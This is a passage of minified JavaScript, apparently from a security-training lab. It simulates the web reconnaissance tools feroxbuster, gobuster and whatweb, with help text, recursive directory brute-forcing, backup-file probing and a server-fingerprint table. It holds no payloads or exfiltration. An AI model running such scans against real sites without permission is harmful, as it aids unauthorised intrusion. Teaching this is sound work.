(Status: ${z.status})${L(z.status)?P.r:""}`}${i["hide-length"]?"":` [Size: ${z.body.length}]`}${K(z)}
`)),X(),W};for(let l of p)for(let f of["",...$]){let g=f?`${l}.${f}`:l;if(await r(g)&&i["discover-backup"]&&!g.endsWith("/")){let z=g.lastIndexOf("/")+1,W=[...["~",".bak",".bak2",".old",".1"].map(le=>g+le),`${g.slice(0,z)}.${g.slice(z)}.swp`];x+=W.length;for(let le of W)await r(le)}}}if(t==="vhost"){let d=J,T=await re(d);T.ok||pt(e,`error on running gobuster on ${d}: ${ue(T,d)}`);let a=await re(d,{headers:[["Host",`${Qt(ne)}.${j}`]]});!i["append-domain"]&&p[0]&&!p[0].includes(".")&&Z("WARN",`the first subdomain to try does not contain a dot (${p[0]}). You might want to use the option to append the base domain otherwise the vhost will be tried as is`);for(let r of p){let l=i["append-domain"]?`${r}.${j}`:r,f=await re(d,{headers:[["Host",l]]});U++,f.ok?f.body!==T.body&&f.body!==a.body&&!E(f.body.length-(i["exclude-hostname-length"]?l.length:0))&&!w(f.status)&&(f.keep(),N(`${l} ${L(f.status)}Status: ${f.status}${L(f.status)?P.r:""} [Size: ${f.body.length}]${K(f)}
`)):G(f,d),X()}}if(t==="fuzz"){let d=(T,a)=>(T??"").split("FUZZ").join(a);for(let T of p){let a=d(J,T),r=await re(a,{body:d(i.body,T),headers:[...c.map(([l,f])=>[d(l,T),d(f,T)]),...i.username?[["Authorization","Basic "+it(ze(d(`${i.username}:${i.password}`,T)))]]:[]]});U++,r.ok?!w(r.status)&&!E(r.body.length)&&(r.keep(),N(`${L(r.status)}[Status=${r.status}] [Length=${r.body.length}] [Word=${T}] ${a}${L(r.status)?P.r:""}${K(r)}
`)):(r.error.code==="refused"&&U===1&&pt(e,`error on running gobuster on ${J}: connection refused`),G(r,a)),X()}}}catch(d){H(d)}return Y(),0}var Er={"u|url":"many","w|wordlist":"str","x|extensions":"many","m|methods":"many",data:"str","H|headers":"many","b|cookies":"many","Q|query":"many","f|add-slash":"bool","p|proxy":"str","P|replay-proxy":"str","a|user-agent":"str","A|random-agent":"bool","S|filter-size":"many","X|filter-regex":"many","W|filter-words":"many","N|filter-lines":"many","C|filter-status":"many","s|status-codes":"many","T|timeout":"int","r|redirects":"bool","k|insecure":"bool","t|threads":"int","n|no-recursion":"bool","d|depth":"int","force-recursion":"bool","e|extract-links":"bool","dont-extract-links":"bool","rate-limit":"int","time-limit":"str","D|dont-filter":"bool","B|collect-backups":"bool","E|collect-extensions":"bool","dont-scan":"many","v|verbosity":"count",silent:"bool","q|quiet":"bool",json:"bool","o|output":"str","no-state":"bool",stdin:"bool","h|help":"bool","V|version":"bool"},zi=`Usage: feroxbuster [OPTIONS]

Options:
  -h, --help       Print help
  -V, --version    Print version

Target selection:
  -u, --url <URL>                       The target URL (required)

Proxy settings:
  -p, --proxy <PROXY>                   Proxy to use for requests (ex: http://127.0.0.1:8118)
  -P, --replay-proxy <REPLAY_PROXY>     Send only unfiltered requests through this proxy

Request settings:
  -a, --user-agent <USER_AGENT>         Sets the User-Agent (default: feroxbuster/2.14.0)
  -x, --extensions <FILE_EXTENSION>...  File extension(s) to search for (ex: -x php -x pdf,js)
  -m, --methods <HTTP_METHODS>...       Which HTTP request method(s) should be sent (default: GET)
      --data <DATA>                     Request's Body
  -H, --headers <HEADER>...             Specify HTTP headers to be used in each request
  -b, --cookies <COOKIE>...             Specify HTTP cookies to be used in each request
  -Q, --query <QUERY>...                Request's URL query parameters (ex: -Q token=stuff)
  -f, --add-slash                       Append / to each request's URL

Request filters:
      --dont-scan <URL>...              URL(s) or regex to exclude from recursion and scans

Response filters:
  -S, --filter-size <SIZE>...           Filter out messages of a particular size
  -X, --filter-regex <REGEX>...         Filter out messages via regular expression matching on the body
  -W, --filter-words <WORDS>...         Filter out messages of a particular word count
  -N, --filter-lines <LINES>...         Filter out messages of a particular line count
  -C, --filter-status <STATUS_CODE>...  Filter out status codes (deny list)
  -s, --status-codes <STATUS_CODE>...   Status Codes to include (allow list) (default: All Status Codes)

Client settings:
  -T, --timeout <SECONDS>               Number of seconds before a request times out (default: 7)
  -r, --redirects                       Allow client to follow redirects
  -k, --insecure                        Disables TLS certificate validation in the client

Scan settings:
  -t, --threads <THREADS>               Number of concurrent threads (default: 50)
  -n, --no-recursion                    Do not scan recursively
  -d, --depth <RECURSION_DEPTH>         Maximum recursion depth, a depth of 0 is infinite recursion (default: 4)
      --force-recursion                 Force recursion attempts on all 'found' endpoints
      --dont-extract-links              Do not extract links from response body
      --rate-limit <RATE_LIMIT>         Limit number of requests per second (per directory) (default: 0, i.e. no limit)
  -w, --wordlist <FILE>                 Path or URL of the wordlist
  -D, --dont-filter                     Don't auto-filter wildcard responses
  -B, --collect-backups                 Automatically request likely backup extensions for "found" urls

Output settings:
      --silent                          Only print URLs
  -q, --quiet                           Hide progress bars and banner
      --json                            Emit JSON logs to --output
  -o, --output <FILE>                   Output file to write results to

Not simulated in this lab: the scan menu, --resume-from, --smart, --thorough, --auto-tune, --collect-words
`,xr=Object.fromEntries(Object.keys(Er).map(e=>[e.split("|")[0],e.split("|").at(-1)]));async function kr(e){let t=`

For more information, try '--help'.`,{o:s,rest:n}=lt(e.args,Er,{on:(L,K,d)=>new ye(L==="unknown"?`error: unexpected argument '${K}' found

Usage: feroxbuster [OPTIONS]${t}`:L==="value"?`error: a value is required for '--${xr[K]??K} <VALUE>' but none was supplied${t}`:`error: invalid value '${d}' for '--${xr[K.replace(/^-+/,"")]??K.replace(/^-+/,"")}': invalid digit found in string${t}`,2)});if(s.help)return e.out(zi),0;if(s.version)return e.out(`feroxbuster 2.14.0
`),0;if(n.length)throw new ye(`error: unexpected argument '${n[0]}' found

Usage: feroxbuster [OPTIONS]${t}`,2);let o=[...s.url??[],...s.stdin?Pe(e.stdin??"").filter(Boolean):[]];if(!o.length)throw new ye(`error: the following required arguments were not provided:
  --url <URL>

Usage: feroxbuster --url <URL>${t}`,2);if(s["status-codes"]&&s["filter-status"])throw new ye(`error: the argument '--status-codes <STATUS_CODE>...' cannot be used with '--filter-status <STATUS_CODE>...'${t}`,2);let u=s.wordlist??"/usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt",i=tt(e,u);if(i)throw new ye(`ERROR: Could not open ${u}: ${i==="no such file or directory"?"No such file or directory (os error 2)":i}${s.wordlist?"":`
Use -w to choose a word list, for example -w /usr/share/wordlists/common.txt`}`,1);let h=Pe(xe(e,u)).map(L=>L.trim()).filter(L=>L&&L[0]!=="#").map(L=>L.replace(/^\//,"")),q=L=>(s[L]??[]).flatMap(K=>K.split(",")).map(K=>K.trim()).filter(Boolean),p=q("extensions").map(L=>L.replace(/^\./,"")),S=q("methods").length?q("methods").map(L=>L.toUpperCase()):["GET"],m=L=>q(L).map(K=>{if(!/^\d+$/.test(K))throw new ye(`error: invalid value '${K}' for '--${L}': invalid digit found in string${t}`,2);return+K}),P=m("filter-size"),O=m("filter-words"),y=m("filter-lines"),C=m("filter-status"),N=m("status-codes"),Z=(s["filter-regex"]??[]).map(L=>at(L)??(()=>{throw new ye(`ERROR: Invalid regular expression: ${L}`,1)})()),_=(s["dont-scan"]??[]).map(L=>/^https?:/.test(L)?{test:K=>K.startsWith(L)}:at(L)??{test:()=>!1}),x=s.threads??50,U=s["no-recursion"]?1:s.depth??4,X=!s["dont-extract-links"],Y=!s.silent&&!s.quiet,H=s["random-agent"]?"Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0":s["user-agent"]??"feroxbuster/2.14.0",F=[...(s.headers??[]).map(L=>{let K=L.indexOf(":");return[L.slice(0,K<0?void 0:K).trim(),K<0?"":L.slice(K+1).trim()]}),...q("cookies").length?[["Cookie",(s.cookies??[]).join("; ")]]:[]],V=new Ye(e,{via:"feroxbuster",ua:H,proxy:s.proxy,insecure:!!s.insecure,timeout:s.timeout??7,threads:x,rate:s["rate-limit"]??0,extra:[["Accept","*/*"],...F]}),ne=new Pt(e),J=e.tty?He:Object.fromEntries(Object.keys(He).map(L=>[L,""])),ce=[],Q=o.map(L=>{L=/^https?:\/\//.test(L)?L:"http://"+L;let K=Oe(L);if(!K)throw new ye(`ERROR: Could not parse ${L} into a valid URL`,1);return`${K.scheme}://${K.host}${K.path.replace(/\/?$/,"/")}`});if(Y){let L=(d,T)=>`     ${d.padEnd(21)} │ ${T}
`,K="─".repeat(27);e.err(`feroxbuster, a small form of the original                ver: 2.14.0
${K}┬${"─".repeat(22)}
${Q.map(d=>L("Target Url",d)).join("")}${L("In-Scope Url",[...new Set(Q.map(d=>Oe(d).hostname))].join(", "))}${L("Threads",x)}${L("Wordlist",u)}${L("Status Codes",N.length?`[${N.join(", ")}]`:(C.length,"All Status Codes!"))}${C.length?L("Status Code Filters",`[${C.join(", ")}]`):""}${L("Timeout (secs)",s.timeout??7)}${L("User-Agent",H)}${s.proxy?L("Proxy",s.proxy):""}${F.map(([d,T])=>L("Header",`${d}: ${T}`)).join("")}${P.map(d=>L("Size Filter",d)).join("")}${X?L("Extract Links","true"):""}${s.output?L("Output File",s.output):""}${p.length?L("Extensions",`[${p.join(", ")}]`):""}${L("HTTP methods",`[${S.join(", ")}]`)}${s.insecure?L("Insecure","true"):""}${s.redirects?L("Follow Redirects","true"):""}${s["no-recursion"]?L("Do Not Recurse","true"):L("Recursion Depth",U===0?"INFINITE":U)}${K}┴${"─".repeat(22)}
`)}let c=ut(Q[0]+e.sh.now()),v=new Set,E=[],I=[],b=[],$=0,w=0,A=null,j=()=>{if(!Y)return;let L=$?Math.min(20,Math.round(w*20/$)):0;ne.show(`[${"#".repeat(L)}${L<20?">"+"-".repeat(19-L):""}] - ${Math.round(V.elapsed/1e3)}s`.padEnd(28)+`${w}/${$}`.padEnd(14)+`found:${E.length}`.padEnd(12)+`errors:${V.errors}`)};V.onTick=j;let D=L=>{let K=L.text;return{l:K===""?0:K.split(`
`).length-(K.endsWith(`
`)?1:0),w:K.split(/\s+/).filter(Boolean).length,c:L.body.length}},ue=L=>L<300?J.grn:L<400?J.yel:L<500?J.red:J.mag,re=(L,K,d,T)=>`${ue(L.status)}${L.status}${J.r} ${d.padStart(8)} ${String(K.l).padStart(8)}l ${String(K.w).padStart(8)}w ${String(K.c).padStart(8)}c ${T}
`,G=(L,K,d)=>N.length&&!N.includes(L.status)||C.includes(L.status)||P.includes(K.c)||O.includes(K.w)||y.includes(K.l)||Z.some(T=>T.test(L.text))||!s["dont-filter"]&&b.some(T=>T.dir===d&&T.status===L.status&&(T.c===K.c||T.w===K.w&&T.l===K.l)),te=async(L,K,d,T,a)=>{let r=`${K} ${L}`;if(v.has(r)||_.some(ee=>ee.test(L)))return;v.add(r);let l=s.query?.length?L+(L.includes("?")?"&":"?")+s.query.join("&"):L,f={method:K,url:l,body:s.data},g=s.redirects?await V.follow(f):await V.send(f);if(!g.ok)return;let z=D(g);if(a==="link"&&g.status===404||G(g,z,d))return;g.keep();let W=g.status>=300&&g.status<400?Ve(L,g.headers.get("location")??""):null;E.push(L);let le=`${g.status} ${K.padStart(8)} ${String(z.l).padStart(8)}l ${String(z.w).padStart(8)}w ${String(z.c).padStart(8)}c ${L}${W?` => ${W}`:""}
`;ne.clear(),e.out(s.silent?L+`
`:re(g,z,K,`${L}${W?` => ${W}`:""}`)),ce.push(s.json?JSON.stringify({type:"response",url:L,path:Oe(L).path,wildcard:!1,status:g.status,method:K,content_length:z.c,line_count:z.l,word_count:z.w,headers:Object.fromEntries([...g.headers].map(([ee,ie])=>[ee.toLowerCase(),ie]))})+`
`:s.silent?L+`
`:le);let ve=W&&W===L+"/"||L.endsWith("/")&&g.status!==404&&L!==d,k=L.endsWith("/")?L:L+"/";if((ve||s["force-recursion"])&&(U===0||T+1<=U)&&!I.some(ee=>ee.url===k)&&I.length<60&&I.push({url:k,lvl:T+1}),s["collect-backups"]&&!L.endsWith("/")&&g.status===200)for(let ee of["~",".bak",".bak2",".old",".1"])await te(L+ee,K,d,T);if(X&&a!=="link2"&&/html|javascript|json/.test(g.headers.get("content-type")??"")){let ee=Oe(L).host,ie=new Set,he=de=>{let Ue=Ve(W??L,de);Ue&&Oe(Ue)?.host===ee&&/^https?:/.test(Ue)&&ie.add(Ue.split("#")[0].split("?")[0])};for(let[de,Ue]of[["a","href"],["link","href"],["script","src"],["img","src"],["form","action"]])for(let Ee of Et(g.text,de))Ee[Ue]&&he(Ee[Ue]);if(/javascript/.test(g.headers.get("content-type")??""))for(let de of g.text.matchAll(/["'`](\/[A-Za-z0-9_\-./]{2,80})["'`]/g))he(de[1]);for(let de of ie){let Ue=Oe(de).path.split("/").filter(Boolean);for(let Ee=1;Ee<Ue.length;Ee++)await te(`${Oe(de).scheme}://${ee}/${Ue.slice(0,Ee).join("/")}/`,"GET",d,Ee,"link");await te(de,"GET",d,Ue.length,"link")}}};try{for(let L of Q){if(!(await V.send({url:L})).ok){ne.clear(),e.err(`Could not connect to ${L}, skipping...
  => error sending request for url (${L})
`);continue}I.push({url:L,lvl:1})}if(!I.length)return e.err(`
ERROR: Could not connect to any target provided
`),1;for(let L=0;L<I.length;L++){let{url:K,lvl:d}=I[L];if($+=h.length*(1+p.length)*S.length,!s["dont-filter"]){let T=[];for(let a of[32,96]){let r=await V.send({url:K+(Qt(c)+Qt(c)+Qt(c)).replace(/-/g,"").slice(0,a)});r.ok&&T.push({x:r,...D(r)})}if(T.length===2&&T[0].x.status===T[1].x.status&&(T[0].c===T[1].c||T[0].w===T[1].w&&T[0].l===T[1].l)){let a=T[0],r=b.some(l=>l.status===a.x.status&&l.c===a.c&&l.w===a.w&&l.l===a.l);b.push({dir:K,status:a.x.status,c:T[0].c===T[1].c?a.c:-1,w:a.w,l:a.l}),!r&&Y&&(ne.clear(),e.out(re(a.x,a,"GET","Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter")))}}for(let T of S)await te(K,T,K,d);for(let T of h)for(let a of["",...p])for(let r of S)await te(K+T+(a?"."+a:"")+(s["add-slash"]&&!T.endsWith("/")?"/":""),r,K,d),w++,j()}}catch(L){if(!(L instanceof ht))throw L;A=L,ne.clear(),Y&&e.err(`Caught ctrl+c. State files are not simulated here.
`)}if(s.output&&Ie(e,s.output,ce.join("")),Y&&(j(),ne.end()),e.sh.note("feroxbuster",E.length),A)throw A;return 0}var os={nginx:{h:{server:/^nginx(?:\/([\d.]+))?/i},about:"A web server that is also used as a reverse proxy and load balancer.",site:"https://nginx.org/"},Apache:{h:{server:/^Apache(?:\/([\d.]+))?/},name:"Apache HTTP Server",about:"The web server of the Apache Software Foundation.",site:"https://httpd.apache.org/"},"Microsoft-IIS":{h:{server:/^Microsoft-IIS(?:\/([\d.]+))?/},name:"IIS",about:"The web server of Windows Server.",site:"https://www.iis.net/",implies:["Windows Server"]},Caddy:{h:{server:/^Caddy/},about:"A web server written in Go.",site:"https://caddyserver.com/"},Tomcat:{b:/Apache Tomcat(?:\/([\d.]+))?/,name:"Apache Tomcat",about:"A server for programs written in Java (servlets, JSP).",site:"https://tomcat.apache.org/"},gunicorn:{h:{server:/^gunicorn(?:\/([\d.]+))?/i},about:"A server for programs written in Python.",site:"https://gunicorn.org/"},Werkzeug:{h:{server:/Werkzeug\/([\d.]+)/},about:"A Python library for web programs. Its server is meant for development only.",site:"https://werkzeug.palletsprojects.com/",implies:["Flask"]},Python:{h:{server:/Python\/([\d.]+)/},about:"A programming language.",site:"https://www.python.org/"},OpenSSL:{h:{server:/OpenSSL\/([\w.]+)/},about:"A library for encryption.",site:"https://www.openssl.org/"},PHP:{h:{"x-powered-by":/PHP(?:\/([\d.]+))?/,server:/PHP\/([\d.]+)/},c:/^PHPSESSID$/,about:"A programming language made for web pages.",site:"https://www.php.net/"},ASP_NET:{h:{"x-aspnet-version":/([\d.]+)/,"x-powered-by":/ASP\.NET/},c:/^ASP\.NET_SessionId$/,b:/name="__VIEWSTATE"/,name:"Microsoft ASP.NET",about:"The web framework of Microsoft.",site:"https://dotnet.microsoft.com/apps/aspnet"},Java:{c:/^JSESSIONID$/,about:"A programming language. The cookie JSESSIONID comes from a Java server.",site:"https://www.java.com/"},Express:{h:{"x-powered-by":/^Express$/},c:/^connect\.sid$/,about:"A web framework for Node.js.",site:"https://expressjs.com/",implies:["Node.js"]},"Next.js":{h:{"x-powered-by":/Next\.js ?([\d.]+)?/},b:/id="__NEXT_DATA__"/,about:"A framework around React.",site:"https://nextjs.org/",implies:["React"]},Django:{c:/^(csrftoken|django_language)$/,b:/name=["']csrfmiddlewaretoken["']/,about:"A web framework for Python.",site:"https://www.djangoproject.com/",implies:["Python"]},Flask:{b:/(?!)/,about:"A small web framework for Python.",site:"https://flask.palletsprojects.com/",implies:["Python"]},"Ruby-on-Rails":{c:/^_[a-z0-9_]+_session$/,b:/<meta name="csrf-param" content="authenticity_token"/,name:"Ruby on Rails",about:"A web framework for Ruby.",site:"https://rubyonrails.org/",implies:["Ruby"]},Phusion:{h:{server:/Phusion Passenger ([\d.]+)?/},about:"A server for Ruby programs.",site:"https://www.phusionpassenger.com/"},Laravel:{c:/^(laravel_session|XSRF-TOKEN)$/,only:/^laravel_session$/,about:"A web framework for PHP.",site:"https://laravel.com/",implies:["PHP"]},"Spring-Boot":{b:/Whitelabel Error Page/,name:"Spring Boot",about:"A framework for Java services.",site:"https://spring.io/projects/spring-boot",implies:["Java"]},Quillpress:{g:/^Quillpress ?([\d.]+)?/,b:/\/qp-(content|includes)\//,about:"A content system for blogs. Fictional, it behaves like the most common system of this kind.",site:"https://quillpress.example/",implies:["PHP","MySQL"]},Girder:{g:/^Girder ?([\d.]+)?/,h:{"x-generator":/^Girder ?([\d.]+)?/},about:"A content system for larger sites. Fictional.",site:"https://girder.example/",implies:["PHP"]},WordPress:{g:/^WordPress ?([\d.]+)?/,b:/\/wp-(content|includes)\//,about:"A content system for blogs and sites.",site:"https://wordpress.org/",implies:["PHP","MySQL"]},Drupal:{g:/^Drupal ?([\d.]+)?/,h:{"x-generator":/^Drupal ?([\d.]+)?/},about:"A content system.",site:"https://www.drupal.org/",implies:["PHP"]},Joomla:{g:/^Joomla!? ?([\d.]+)?/,about:"A content system.",site:"https://www.joomla.org/",implies:["PHP"]},Hugo:{g:/^Hugo ([\d.]+)?/,about:"A program that builds static sites.",site:"https://gohugo.io/"},JQuery:{s:/jquery(?:[-.]([\d.]+?))?(?:\.slim)?(?:\.min)?\.js(?:\?ver=([\d.]+))?/i,name:"jQuery",about:"A JavaScript library.",site:"https://jquery.com/"},Bootstrap:{s:/bootstrap(?:[-.@/]([\d.]+?))?(?:\.bundle)?(?:\.min)?\.(?:js|css)/i,b:/bootstrap(?:[-@/]([\d.]+))?[^"']*\.min\.css/i,about:"Ready-made styles for pages.",site:"https://getbootstrap.com/"},"Vue.js":{s:/vue(?:[-.@]([\d.]+))?(?:\.global)?(?:\.prod|\.min)?\.js/i,about:"A JavaScript framework.",site:"https://vuejs.org/"},React:{s:/react(?:-dom)?(?:[-.@]([\d.]+))?(?:\.production)?(?:\.min)?\.js/i,b:/data-reactroot/,about:"A JavaScript library for user interfaces.",site:"https://react.dev/"},AngularJS:{s:/angular(?:[-.@]([\d.]+))?(?:\.min)?\.js/i,b:/\bng-app=/,about:"An older JavaScript framework.",site:"https://angularjs.org/"},GraphQL:{b:/graphiql|GraphQL Playground/i,about:"A query language for APIs.",site:"https://graphql.org/"},"Swagger-UI":{b:/swagger-ui/i,name:"Swagger UI",about:"Pages that describe an API and let you try it.",site:"https://swagger.io/tools/swagger-ui/"},Varnish:{h:{via:/varnish(?:.*?([\d.]+)\))?/i,"x-varnish":/./},about:"A cache in front of web servers.",site:"https://varnish-cache.org/"},Cloudflare:{h:{server:/^cloudflare$/i,"cf-ray":/./},about:"A network of servers in front of sites.",site:"https://www.cloudflare.com/"}};function Ps(e,{cookies:t}={}){let s=e.text??"",n=e.headers,o=new Map,u=t??n.all("set-cookie").map(p=>p.split("=")[0].trim()),i=Et(s,"meta").filter(p=>/^generator$/i.test(p.name??"")).map(p=>p.content??""),h=[...Et(s,"script").map(p=>p.src),...Et(s,"link").map(p=>p.href)].filter(Boolean),q=(p,S,m)=>{let P=o.get(p);P?(S&&!P.version&&(P.version=S),P.from.includes(m)||P.from.push(m)):o.set(p,{id:p,name:os[p]?.name??p.replace(/_/g,"."),version:S||"",from:[m]})};for(let[p,S]of Object.entries(os)){for(let[O,y]of Object.entries(S.h??{}))for(let C of n.all(O)){let N=y.exec(C);N&&q(p,N[1],`${O} header`)}let m=S.only??S.c;if(m)for(let O of u)m.test(O)&&q(p,"",`cookie ${O}`);for(let O of i){let y=S.g?.exec(O);y&&q(p,y[1],"meta generator")}for(let O of h){let y=S.s?.exec(O);y&&q(p,y[1]??y[2],"script address")}let P=S.b&&s.length<4e5?S.b.exec(s):null;P&&q(p,/^[\d.]+$/.test(P[1]??"")?P[1]:"","page")}return[...o.values()]}var Tr=e=>{let t=new Set(e.map(n=>n.name)),s=[];for(let n of e)for(let o of os[n.id]?.implies??[])t.has(o)||(t.add(o),s.push({id:o,name:o,version:"",from:["implied"]}));return[...e,...s]},Rr=e=>{let t=/\((Ubuntu|Debian|CentOS|Red Hat|Rocky|Fedora|Unix|Win32|Win64)[^)]*\)/i.exec(e??"");return t?{ubuntu:"Ubuntu Linux",debian:"Debian Linux",centos:"CentOS","red hat":"Red Hat Linux",rocky:"Rocky Linux",fedora:"Fedora Linux",unix:"Unix",win32:"Windows (32 bit)",win64:"Windows (64 bit)"}[t[1].toLowerCase()]:null},Ar=e=>[...new Set([...ws(e).matchAll(/[A-Za-z0-9._%+-]+@[A-Za-z0-9-]+(?:\.[A-Za-z0-9-]+)*\.[A-Za-z]{2,10}\b/g)].map(t=>t[0]))];var Xi={"i|input-file":"str","a|aggression":"str","U|user-agent":"str","H|header":"many","follow-redirect":"str","max-redirects":"int","u|user":"str","c|cookie":"str","cookie-jar":"str","no-cookies":"bool",proxy:"str","proxy-user":"str","p|plugins":"str","l|list-plugins":"bool","I|info-plugins":"bool","g|grep":"str","v|verbose":"count",color:"str",colour:"str","q|quiet":"bool","no-errors":"bool","log-brief":"str","log-verbose":"str","log-errors":"str","log-json":"str","t|max-threads":"int","open-timeout":"int","read-timeout":"int",wait:"int","h|help":"bool",short:"bool",version:"bool","url-prefix":"str","url-suffix":"str",debug:"bool"},Ji=`Usage: whatweb [options] <URLs>

TARGET SELECTION:
  <TARGETs>                     Enter URLs, hostnames, IP adresses, filenames or
                                IP ranges in CIDR format, for example 10.20.4.0/24
  --input-file=FILE, -i         Read targets from a file.

TARGET MODIFICATION:
  --url-prefix                  Add a prefix to target URLs.
  --url-suffix                  Add a suffix to target URLs.

AGGRESSION:
  --aggression, -a=LEVEL        Set the aggression level. Default: 1.
  1. Stealthy                   Makes one HTTP request per target and also
                                follows redirects.
  3. Aggressive                 If a level 1 plugin is matched, additional
                                requests will be made.

HTTP OPTIONS:
  --user-agent, -U=AGENT        Identify as AGENT instead of WhatWeb/0.6.4.
  --header, -H                  Add an HTTP header. eg "Foo:Bar".
  --follow-redirect=WHEN        Control when to follow redirects: never, http-only,
                                meta-only, same-site, always. Default: always.
  --max-redirects=NUM           Maximum number of redirects. Default: 10.

AUTHENTICATION:
  --user, -u=<user:password>    HTTP basic authentication.
  --cookie, -c=COOKIES          Use cookies, e.g. 'name=value; name2=value2'.

PROXY:
  --proxy <hostname[:port]>     Set proxy hostname and port.

PLUGINS:
  --list-plugins, -l            List all plugins.
  --plugins, -p=LIST            Select plugins, comma separated.
  --grep, -g=STRING|REGEXP      Search for STRING or a Regular Expression.

OUTPUT:
  --verbose, -v                 Verbose output includes plugin descriptions.
  --colour, --color=WHEN        never, always, or auto. Default: auto.
  --quiet, -q                   Do not display brief logging to STDOUT.
  --no-errors                   Suppress error messages.

LOGGING:
  --log-brief=FILE              Log brief, one-line output.
  --log-verbose=FILE            Log verbose output.
  --log-errors=FILE             Log errors.
  --log-json=FILE               Log JSON format.

PERFORMANCE & STABILITY:
  --max-threads, -t             Number of simultaneous threads. Default: 25.
  --open-timeout                Time in seconds. Default: 15.

HELP & MISCELLANEOUS:
  --short                       Print short help.
  --help, -h                    This help.
  --version                     Display version information.

EXAMPLE USAGE:
* Scan one site.
  whatweb shop.example
* Scan with plugin descriptions.
  whatweb -v shop.example
* Scan the local network quickly and suppress errors.
  whatweb --no-errors 10.20.4.0/24
`,Vi=new Set("server date content-type content-length connection last-modified etag accept-ranges set-cookie location cache-control expires pragma vary transfer-encoding content-encoding keep-alive x-powered-by x-frame-options x-xss-protection strict-transport-security www-authenticate via age allow content-language x-ua-compatible x-aspnet-version link content-disposition".split(" ")),to={Country:"Shows the country the IP address belongs to. Private and documentation addresses belong to none.",HTTPServer:"HTTP server header string. It often names the operating system too.",IP:"IP address of the target.",Title:"The title of the page.",Cookies:"Names of the cookies that the page sets.",HttpOnly:"Cookies with this flag cannot be read by scripts.",Script:"Kinds of script on the page.",Email:"Mail addresses in the page.",MetaGenerator:"The page says which program made it.",PasswordField:"Name of a password field: there is a login form.",RedirectLocation:"Where the server sends the browser.",UncommonHeaders:"Headers that most sites do not send.","X-Powered-By":"This header names the software behind the site.","X-Frame-Options":"Says whether other sites may show this page in a frame.","Strict-Transport-Security":"Tells browsers to use HTTPS only.","WWW-Authenticate":"The page asks for a sign-in with a browser window.",HTML5:"The page begins with the doctype of HTML5.",PoweredBy:'Text such as "powered by" in the page.',Frame:"The page contains frames.","Via-Proxy":"A proxy added its name.","X-UA-Compatible":"A setting for old Internet Explorer.","X-XSS-Protection":"A setting for a filter in old browsers.","Content-Language":"The language of the page.",Grep:"Your own search text was found."};function Qi(e,t,s){let n=e.headers,o=e.text,u=[],i=(_,x=[],U="")=>u.push([_,x,U]),h=_=>n.get(_),q=Ps(e);for(let _ of q)i(_.id,_.version?[_.version]:[],_.from.join(", "));i("Country",["RESERVED","ZZ"]),i("IP",[e.ip]),h("server")&&i("HTTPServer",[Rr(h("server")),h("server")].filter(Boolean));let p=Os(o);p!==null&&i("Title",[p]);let S=n.all("set-cookie");if(S.length){i("Cookies",[...new Set(S.map(x=>x.split("=")[0]))]);let _=S.filter(x=>/;\s*httponly/i.test(x)).map(x=>x.split("=")[0]);_.length&&i("HttpOnly",[...new Set(_)])}if(h("location")&&i("RedirectLocation",[Ve(t,h("location"))??h("location")]),h("x-powered-by")&&i("X-Powered-By",[h("x-powered-by")]),h("x-frame-options")&&i("X-Frame-Options",[h("x-frame-options")]),h("strict-transport-security")&&i("Strict-Transport-Security",[h("strict-transport-security")]),h("x-xss-protection")&&i("X-XSS-Protection",[h("x-xss-protection")]),h("x-ua-compatible")&&i("X-UA-Compatible",[h("x-ua-compatible")]),h("content-language")&&i("Content-Language",[h("content-language")]),h("via")&&i("Via-Proxy",[h("via")]),h("www-authenticate")){let _=/^(\w+)(?:.*?realm="([^"]*)")?/i.exec(h("www-authenticate"));i("WWW-Authenticate",[_?.[2],_?.[1]].filter(Boolean))}let m=[...new Set([...n].map(([_])=>_.toLowerCase()).filter(_=>!Vi.has(_)))];m.length&&i("UncommonHeaders",[m.join(",")]),/^\s*<!doctype html>/i.test(o)&&i("HTML5");let P=Et(o,"meta").filter(_=>/^generator$/i.test(_.name??"")&&_.content).map(_=>_.content);P.length&&i("MetaGenerator",P);let O=Et(o,"input").filter(_=>/^password$/i.test(_.type??""));O.length&&i("PasswordField",[...new Set(O.map(_=>_.name).filter(Boolean))]);let y=Et(o,"script");y.length&&i("Script",[...new Set(y.map(_=>_.type).filter(Boolean))]),Et(o,"iframe").length&&i("Frame");let C=Ar(o);C.length&&i("Email",C);let N=[...o.matchAll(/powered by\s+(?:<[^>]+>\s*)*([A-Za-z][\w.-]*)/gi)].map(_=>_[1]);if(N.length&&i("PoweredBy",[...new Set(N)]),s.grep){let _=/^\/(.*)\/$/.exec(s.grep),x;try{x=_?new RegExp(_[1]).test(o):o.includes(s.grep)}catch{x=!1}x&&i("Grep",[s.grep])}let Z=s.plugins?new Set(s.plugins.toLowerCase().split(",").map(_=>_.trim().replace(/^\+/,""))):null;return u.filter(([_])=>!Z||Z.has(_.toLowerCase())).map(([_,x,U])=>[_==="ASP_NET"?"ASP_NET":_,x,U]).sort((_,x)=>_[0]<x[0]?-1:1)}var Ki=e=>{let t=/^(\d+)\.(\d+)\.(\d+)\.(\d+)\/(\d+)$/.exec(e);if(t){let n=+t[5];if(n<22||n>32)return[];let o=(+t[1]<<24|+t[2]<<16|+t[3]<<8|+t[4])>>>0,u=2**(32-n),i=Math.floor(o/u)*u;return Array.from({length:u},(h,q)=>i+q).map(h=>[h>>>24,h>>>16&255,h>>>8&255,h&255].join("."))}let s=/^(\d+\.\d+\.\d+\.)(\d+)-(\d+)$/.exec(e);return s&&+s[3]<256?Array.from({length:Math.max(0,s[3]-s[2]+1)},(n,o)=>s[1]+(+s[2]+o)):null};async function Lr(e){let{o:t,rest:s}=lt(e.args,Xi,{abbrev:!0,on:(C,N)=>new ye(C==="value"?`whatweb: option '${N.length>1?"--"+N:"-- "+N}' requires an argument`:`whatweb: unrecognized option '${N}'`,1)});if(t.version)return e.out(`WhatWeb version 0.6.4 ( https://morningstarsecurity.com/research/whatweb/ )
`),0;if(t.help)return e.out(Ji),0;if(t["list-plugins"]||t["info-plugins"]){let C=[...Object.keys(os),...Object.keys(to)].sort((N,Z)=>N.localeCompare(Z));return e.out(`WhatWeb Plugin List

Plugin Name - Description
${"-".repeat(80)}
${C.map(N=>`${N} - ${to[N]??os[N].about}`).join(`
`)}
${"-".repeat(80)}
Total: ${C.length} Plugins
